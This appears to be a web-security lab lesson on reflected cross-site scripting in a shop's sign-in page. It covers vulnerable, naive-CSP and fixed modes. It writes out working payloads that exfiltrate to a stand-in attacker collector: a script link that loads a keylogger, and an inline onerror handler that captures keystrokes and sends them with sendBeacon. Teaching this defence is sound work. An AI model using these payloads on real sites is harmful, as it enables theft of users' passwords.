---
id: xss-keylogger
category: A03
vulnerability: Cross-site scripting
title: A sign-in link that records the password
target: shop
entry: login
modes: vulnerable, naive, fixed
order: 140
cwe: CWE-79
severity: 3
severity_reason: Records one victim's password as they type it
guide-5-field: customer
guide-6-field: secret
guide-6-submit: default
guide-1-why: The page prints `msg` as HTML, so the link writes part of the real sign-in page. After the notice, its `<script>` loads `k.js` from the attacker's collector.
guide-2-why: The victim bot plays Erik: it opens the link, types his username and password key by key and presses Enter. `k.js` sees every key and sends them to the collector.
guide-3-why: The collector's Callbacks page for this mode: the newest row's path ends with what Erik typed, his username and his password, with Tab shown as `/`.
guide-4-why: The attacker now uses the password in their own browser, the Victim pane: the shop's ordinary sign-in page.
guide-5-why: Erik's username, as the keylogger recorded it.
guide-6-why: His password, from the same row. The shop signs us in as Erik: a password keeps working after he signs out.
guide-7-why: The naive fix sends `script-src 'self' 'unsafe-inline'`. `k.js` is on another origin, so Erik's browser refuses to load it, and nothing is sent.
guide-8-why: `'unsafe-inline'` still allows handler attributes. This `onerror` sets `document.onkeydown` to collect the keys and `document.onsubmit` to send them with `sendBeacon`, in the path: no script file needed.
guide-9-why: The Callbacks page for Naive: the inline handler's request carries Erik's username and password again.
guide-10-why: Fixed never prints text from the link. The attacker's link opens a sign-in page with no notice and no script.
guide-11-why: `msg=expired` is a code: the page shows the one sentence the shop wrote for it, encoded.
summary-vulnerability: The sign-in page writes the link's `msg` into the page unescaped with `new Safe(msg)`, so a `<script src>` in the link runs in the shop's origin.
summary-exploit: A `<script src>` in the link loads the attacker's keylogger, which sends Erik's username and password to the collector as he types them.
summary-fix: The link carries a code and the page shows only notices it knows, encoded, under a strict CSP.
guide-3-highlight: /oob/vulnerable/erik.lund/lingonberry-2021
guide-6-highlight: Welcome back, erik.lund
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
source: shop/src/variants/xss-keylogger
---

## What

When a session times out, Nordvik's shop sends the customer back to the sign-in page with a notice in
the address, such as `login?msg=Please sign in.` The page prints `msg` above the form, exactly as the
link says.

So whoever writes the link writes part of the sign-in page. The attacker emails Erik, a customer, a link
to the real shop's real sign-in page. Its notice reads as usual, and after the text it loads a
**keylogger** from the attacker's server. Erik signs in as he always does, and every key he presses goes
to the attacker: his username and his password. This is reflected cross-site scripting used to
**steal credentials**, on the one page where people type them.

## Demo

Erik is played by the **victim bot**: a headless browser in the lab that opens the link, then types his
username and password key by key and presses Enter, as a person does.

**1. Vulnerable.** This is the link the attacker emails. The notice is a real one, and the `<script>`
after it loads `k.js` from the attacker's collector, `{{collector}}`:

```victim-link
login?msg=Please sign in.<script src=//{{collector}}/k.js></script>
```

The page looks exactly like the shop's sign-in page with an ordinary notice. Now Erik follows the link
and signs in (a bot path is one word, so its spaces are written `%20`):

```victim-bot
erik-follows-link login?msg=Please%20sign%20in.<script%20src=//{{collector}}/k.js></script>
```

Erik is on his account page, and nothing looked wrong. The keylogger sent every key he pressed to the
collector, in the address of one request. Open the collector's Callbacks page for this mode:

```attacker-web
loot/oob
```

The newest row's path is `/oob/vulnerable/erik.lund/lingonberry-2021`: his username, then his password
(Tab became `/`). The attacker uses them in their own browser, the Victim pane. Open the shop's sign-in
page:

```victim-link
login
```

and sign in as Erik:

```victim
erik.lund
```

```victim
lingonberry-2021
```

"Welcome back, erik.lund": his account. Unlike a stolen session, a password keeps working after Erik
signs out, and on every other site where he uses it.

**2. Naive fix.** Switch to *Naive fix* (press `2`). The naive fix adds a Content-Security-Policy:
`script-src 'self' 'unsafe-inline'`. Have Erik follow the same link:

```victim-bot
erik-follows-link login?msg=Please%20sign%20in.<script%20src=//{{collector}}/k.js></script>
```

The trace shows `blocked by CSP: Loading the script 'http://{{collector}}/k.js' violates…`, and the
collector got nothing: `k.js` is on another origin, and the policy allows scripts only from the shop.
But the notice is still printed raw, and `'unsafe-inline'` allows every inline script and event
handler. So the attacker writes the keylogger into the link itself, as an `onerror` handler that
listens on the whole `document` and sends the keys when the form is submitted:

```victim-bot
erik-follows-link login?msg=Please%20sign%20in.<img%20src=x%20onerror="let%20b='';document.onkeydown=e=>{b=b.concat(e.key.length>1?'/':e.key)};document.onsubmit=()=>navigator.sendBeacon('//{{collector}}/oob/naive/'.concat(b))">
```

```attacker-web
loot/oob
```

`/oob/naive/erik.lund/lingonberry-2021/`: the same password, with no script file. The policy has no
`connect-src`, so `sendBeacon` may send it anywhere.

**3. Fixed.** Switch to *Fixed* (press `3`) and open the attacker's link again:

```victim-link
login?msg=Please sign in.<script src=//{{collector}}/k.js></script>
```

The sign-in page shows no notice at all, and nothing loads from the collector: press Run on Erik's
links and he signs in, and nothing reaches it. This is the link the fixed shop sends itself:

```victim-link
login?msg=expired
```

It shows the real notice, "Your session has expired. Please sign in again."

## Why

`vulnerable.ts` turns the link's text into markup:

```ts
return msg ? new Safe(msg) : undefined;
```

- `new Safe(msg)` says "this is already HTML". `msg` is whatever the link says, and anyone can write a
  link. The shop's own redirect only ever sends one sentence, but the page accepts any.
- The page is the sign-in form. A script there sees every key pressed in it, before the form is sent and
  before HTTPS or password hashing play any part.
- The naive mode keeps that line and sends `script-src 'self' 'unsafe-inline'`. That blocks
  `<script src>` from another origin, and nothing else: `'unsafe-inline'` allows every inline
  `<script>` and every `onerror`, `onload` and other handler attribute, which is where injected markup
  puts its code.

## Fix

`fixed.ts` never shows text from the link. The link carries a code, and the page writes only messages it
knows, encoded:

```ts
const NOTICES: Record<string, string> = { expired: "Your session has expired. Please sign in again." };
export const fixed: ModeFactory = (deps) =>
  keyloggerRouter(
    deps,
    (req) => {
      const msg = msgOf(req);
      return msg !== undefined && Object.hasOwn(NOTICES, msg) ? html`${NOTICES[msg]}` : undefined;
    },
    strictCsp(presenterOrigin),
  );
```

- **Show messages by code, never echo text.** `login?msg=expired` picks a sentence the shop wrote; any
  other `msg` shows nothing. `Object.hasOwn` keeps `msg=constructor` from finding something on the
  object's prototype. Where a value from a request must be shown, encode it (`` html`${…}` ``).
- **A CSP with `'unsafe-inline'` stops only `<script src>`.** Injected markup brings its own inline
  code, so that policy protects nothing an attacker needs.
- **The real CSP is `script-src 'self'`** (or nonces or hashes, when a page needs inline script), with
  `connect-src 'self'` so a script cannot send data away. `strictCsp` sends both.
- **The CSP is a layer, not the fix.** It limits what an injected script can do; the fix is that
  nothing gets injected.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Any text a page prints from its address is the link writer's text. On a sign-in page, that is a
  keylogger in front of the password field.
- A stolen password is worse than a stolen session: it outlives sign-out and is often reused elsewhere.
- Show fixed messages by code instead of echoing them, and encode every value you do show.
- `'unsafe-inline'` turns a Content-Security-Policy off for injected markup. Use `script-src 'self'` or
  nonces, and treat the policy as defence in depth.
- Weakness: [CWE-79: Improper Neutralization of Input During Web Page Generation](https://cwe.mitre.org/data/definitions/79.html).
- Further reading: the [OWASP Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html).
